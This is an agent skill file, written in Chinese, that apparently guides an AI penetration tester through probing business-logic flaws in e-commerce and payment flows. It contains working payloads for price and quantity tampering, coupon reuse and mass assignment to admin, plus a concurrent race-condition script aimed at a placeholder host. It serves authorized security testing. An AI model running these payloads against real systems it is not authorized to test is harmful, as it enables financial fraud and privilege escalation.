---
name: web-business-logic-deep
description: 判断业务逻辑漏洞（价格篡改、数量负数、优惠券复用、条件竞争、批量赋值、流程跳步）时调用。含并发脚本与"业务影响量化"的判定法——逻辑漏洞没有特征串可匹配，只能靠流程推演和实际收益证明。
---

# 业务逻辑漏洞深挖

**适用**：电商下单、支付、优惠券、积分、签到、提现、审批流、库存、会员等级、邀请返利。

**核心难点**：逻辑漏洞**没有 payload 特征**，扫描器扫不出来。只能靠：① 读懂业务规则 ② 找出规则边界 ③ 构造越界操作 ④ **量化实际收益**证明危害。

---

## 一、先读懂规则（不做这步等于瞎打）

```
1. 走一遍完整业务流程（注册→下单→支付→退款）
2. 记下每一步的：请求、参数、服务端校验点、返回值
3. 找出隐含的假设：
   - 金额由前端传？还是后端算？
   - 数量有下限吗？有上限吗？
   - 优惠券只能用一个？能叠加吗？
   - 状态流转只能按 A→B→C？能跳到 C 吗？
   - 同一操作能重复提交吗？
```

**工具**：用 traffic_search 把整个流程的请求拉出来看。

---

## 二、金额与数量类（最高频）

```bash
# ① 负数
-d '{"product_id":1,"quantity":-1,"price":100}'
# 效果：订单总额变负 / 库存增加 / 退款金额翻倍

# ② 零值 / 极小数
-d '{"quantity":0}'
-d '{"price":0}'
-d '{"price":0.01}'
-d '{"amount":0.000001}'

# ③ 整数溢出 / 超大值
-d '{"quantity":2147483648}'
-d '{"quantity":99999999999999999999}'
-d '{"price":1e308}'

# ④ 精度攻击（浮点）
-d '{"price":0.1,"quantity":3}'     # 总额 0.30000000000000004 是否被截断
-d '{"amount":1.005}'                # 四舍五入方向

# ⑤ 单位混淆
-d '{"price":100,"currency":"USD"}' → 改成 currency=JPY 或 CNY
-d '{"amount":100}'   # 分 vs 元：传 100 还是 1.00？

# ⑥ 客户端算价 vs 服务端算价
# 若请求里同时有 price 和 product_id，改 price 看服务端是否采信
-d '{"product_id":1,"price":1}'      # 原价 1000

# ⑦ 运费 / 税费
-d '{"shipping":-100}'
-d '{"tax":0}'
```

**判定**：订单总额/实付金额确实变小，或账户余额确实增加 → 确认。
**只改了请求但服务端重算忽略** → 排除。

---

## 三、优惠券 / 积分 / 返利

```bash
# ① 重复使用
# 用同一 coupon 连续下单两次，第二次是否仍抵扣

# ② 叠加使用
-d '{"coupons":["A","B","C"]}'       # 原本只允许一个

# ③ 并发使用（同一券同时用 N 次）→ 见第五节竞态

# ④ 越权用他人券
-d '{"coupon_id":"<别人的券id>"}'

# ⑤ 面额篡改
-d '{"coupon_code":"SAVE10","discount":9999}'

# ⑥ 过期券 / 未生效券
# 改请求里的时间戳，或用过期券

# ⑦ 积分负数兑换
-d '{"points":-1000}'
# 兑换后余额变多

# ⑧ 退款不退券 / 退款返回积分后仍能用券
```

---

## 四、流程与状态（跳步 / 乱序 / 重复）

```bash
# ① 跳步：直接调最后一步接口
# 正常：/order/create → /order/pay → /order/confirm
curl -s -X POST http://TARGET/api/order/confirm -d '{"order_id":123}'
# 若未支付也能确认收货 → 逻辑漏洞

# ② 乱序：先退款后支付
# ③ 重复提交（幂等性缺失）
for i in 1 2 3 4 5; do curl -s -X POST http://TARGET/api/withdraw -d '{"amount":100}' & done; wait
# 并发提现 → 重复扣款/重复发放

# ④ 状态回退：已取消的订单能否重新支付
# ⑤ 审批流绕过：跳过审批直接调执行接口
# ⑥ 试用期重置：改请求里的时间/设备标识重复领试用
```

---

## 五、条件竞争（并发）—— 用脚本实测

**工具**：`/usr/bin/python3` + `httpx`（已装）

```python
#!/usr/bin/env python3
# race.py —— 并发竞态测试模板
import asyncio, httpx, sys

URL = "http://TARGET/api/redeem"        # ← 改这里
HEADERS = {"Authorization": "Bearer TOKEN", "Content-Type": "application/json"}
BODY = {"coupon": "SAVE100"}            # ← 改这里
N = 30                                  # 并发数

async def one(c, i):
    try:
        r = await c.post(URL, json=BODY, headers=HEADERS, timeout=10)
        return r.status_code, r.text[:120]
    except Exception as e:
        return "ERR", str(e)[:80]

async def main():
    limits = httpx.Limits(max_connections=N, max_keepalive_connections=N)
    async with httpx.AsyncClient(limits=limits, timeout=15) as c:
        # 预热连接，避免握手差异导致请求没真正同时到达
        await asyncio.gather(*[c.get(URL.rsplit('/',1)[0], headers=HEADERS) for _ in range(3)],
                             return_exceptions=True)
        tasks = [one(c, i) for i in range(N)]
        res = await asyncio.gather(*tasks)
    ok = [r for r in res if r[0] == 200]
    print(f"成功 {len(ok)}/{N}")
    for r in res[:10]:
        print(r)
    # 关键判据：成功数 > 1 且业务上只应成功 1 次 → 竞态确认

asyncio.run(main())
```

**典型竞态目标**：
```
优惠券核销（应只成功 1 次）
余额提现（应只扣 1 次）
库存扣减（不应超卖）
签到/领红包（应只领 1 次）
邀请奖励（应只发 1 次）
限额操作（每日 1 次 → 并发突破）
```

**判定**：`成功数 > 1` 且业务规则规定只允许 1 次 → 确认。配合查余额/券状态核实。

---

## 六、批量赋值 / 越权字段

```bash
# 在自己资料的更新请求里塞敏感字段
curl -s -X PUT http://TARGET/api/user/profile \
  -H "Content-Type: application/json" \
  -d '{"nickname":"x","role":"admin","is_admin":true,"balance":999999,"vip_level":99,"verified":true,"company_id":1}'
# 然后 /api/me 看哪些字段被改了

# 常见可写字段名
role, roles, isAdmin, is_admin, admin, type, userType, level, vip, balance,
credit, points, status, verified, email_verified, tenant_id, company_id, org_id,
permissions, scopes, department, group_id
```

**判定**：改动后 `/api/me` 或管理接口确实生效 → 确认（能升到 admin 则 critical）。

---

## 七、量化危害（这一步决定 severity）

逻辑漏洞必须说清"实际能造成什么"：

```
例：负数购买
  ❌ "quantity 参数接受负数" ← 不算结论
  ✅ "quantity=-1 后订单总额从 ¥1000 变为 -¥1000，账户余额从 ¥500 增加到 ¥1500，
      实际提现测试确认可提现 → 可无限刷余额"

例：优惠券并发
  ❌ "存在竞态条件"
  ✅ "30 并发请求同一张 100 元券，28 次核销成功，账户获得 2800 元抵扣额度"
```

```bash
# 验证资金类影响时，用余额前后对比
BEFORE=$(curl -s http://TARGET/api/me | jq -r .balance)
# ...执行利用...
AFTER=$(curl -s http://TARGET/api/me | jq -r .balance)
echo "余额: $BEFORE -> $AFTER"
```

**注意**：涉及真实资金的测试要**只用自己账号的小额**，测试完复原。禁止造成真实经济损失。

---

## 八、取证与写回

```
vulnclass:
  business-logic → 业务逻辑缺陷
  race-condition → 条件竞争
  mass-assignment → 批量赋值

severity:
  critical → 直接资金损失（刷余额/免费购物/无限提现）、权限提升到 admin
  high     → 有限资金损失、绕过付费、突破核心业务限制
  medium   → 逻辑异常但无可直接变现路径
  low      → 流程不规范但无实际影响
```

**证据必须含"量化结果"**：
```
traffic_refs = [
  {role:"baseline", note:"正常下单：quantity=1，总额 ¥1000"},
  {role:"proof",    note:"quantity=-1 的请求 + 返回总额 -¥1000"},
  {role:"verification", note:"余额从 ¥500 变为 ¥1500 的 /api/me 响应"}
]
evidence: "负数数量导致订单金额反转；实测余额增加 1000 元；30 并发测试中 28 次成功核销同一券"
```

排除时：
```
record_fact(
  summary="<下单接口> 未发现业务逻辑漏洞",
  detail="试过负数(-1/-999)、零值、超大值(2^31/2^63)、小数精度、单位混淆、客户端改价（服务端重算忽略）、运费负数；并发 30 次测试仅 1 次成功（幂等正常）",
  confidence="observed"
)
```

---

## 九、完成定义

- [ ] 已完整走一遍业务流程并记录每步参数与服务端校验点
- [ ] 金额/数量：负数、零值、超大、精度、单位、客户端改价 6 类都试过
- [ ] 优惠券/积分：重复、叠加、并发、越权、面额、过期 6 类
- [ ] 流程：跳步、乱序、重复提交、状态回退
- [ ] **并发测试用真实脚本跑过**（不是"理论上可能有竞态"）
- [ ] 批量赋值：至少试了 8 个常见敏感字段
- [ ] 危害已**量化**（余额变化多少、成功几次）
- [ ] 确认 → finding 带 baseline+proof+verification 与量化数字
- [ ] 排除 → fact 列明试过的边界
